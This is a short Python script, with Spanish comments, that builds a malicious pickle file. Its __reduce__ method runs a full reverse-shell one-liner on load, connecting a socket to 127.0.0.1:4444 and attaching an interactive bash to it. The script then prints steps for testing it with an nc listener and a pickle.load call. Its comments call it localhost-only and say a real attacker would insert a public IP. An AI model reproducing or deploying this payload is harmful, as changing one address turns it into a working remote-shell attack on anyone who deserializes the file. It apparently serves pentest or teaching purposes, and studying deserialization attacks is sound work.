import pickle
import os

# =============================================================
# REVERSE SHELL REAL (localhost only)
# =============================================================
# Este payload abre una conexion TCP a 127.0.0.1:4444 y conecta
# stdin/stdout/stderr a esa conexion. Quien tenga un listener
# en ese puerto recibe una shell interactiva.
#
# IMPORTANTE: Solo conecta a localhost. En un ataque real el
# atacante pondria su IP publica.

class RealReverseShell:
    def __reduce__(self):
        # Reverse shell clasico en Python
        # Mismo one-liner que se usa en pentesting real
        code = (
            "import socket,subprocess,os\n"
            "s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)\n"
            "s.connect(('127.0.0.1',4444))\n"
            "os.dup2(s.fileno(),0)\n"  # stdin -> socket
            "os.dup2(s.fileno(),1)\n"  # stdout -> socket
            "os.dup2(s.fileno(),2)\n"  # stderr -> socket
            "subprocess.call(['/bin/bash','-i'])\n"
        )
        return (exec, (code,))

print("[*] Creando pickle con reverse shell REAL (localhost:4444)")
with open("malicious_real_revshell.pkl", "wb") as f:
    pickle.dump(RealReverseShell(), f)
print("[+] malicious_real_revshell.pkl creado")
print("")
print("Para probarlo:")
print("  Terminal 1:  nc -lvnp 4444")
print("  Terminal 2:  python3 -c \"import pickle; pickle.load(open('malicious_real_revshell.pkl','rb'))\"")
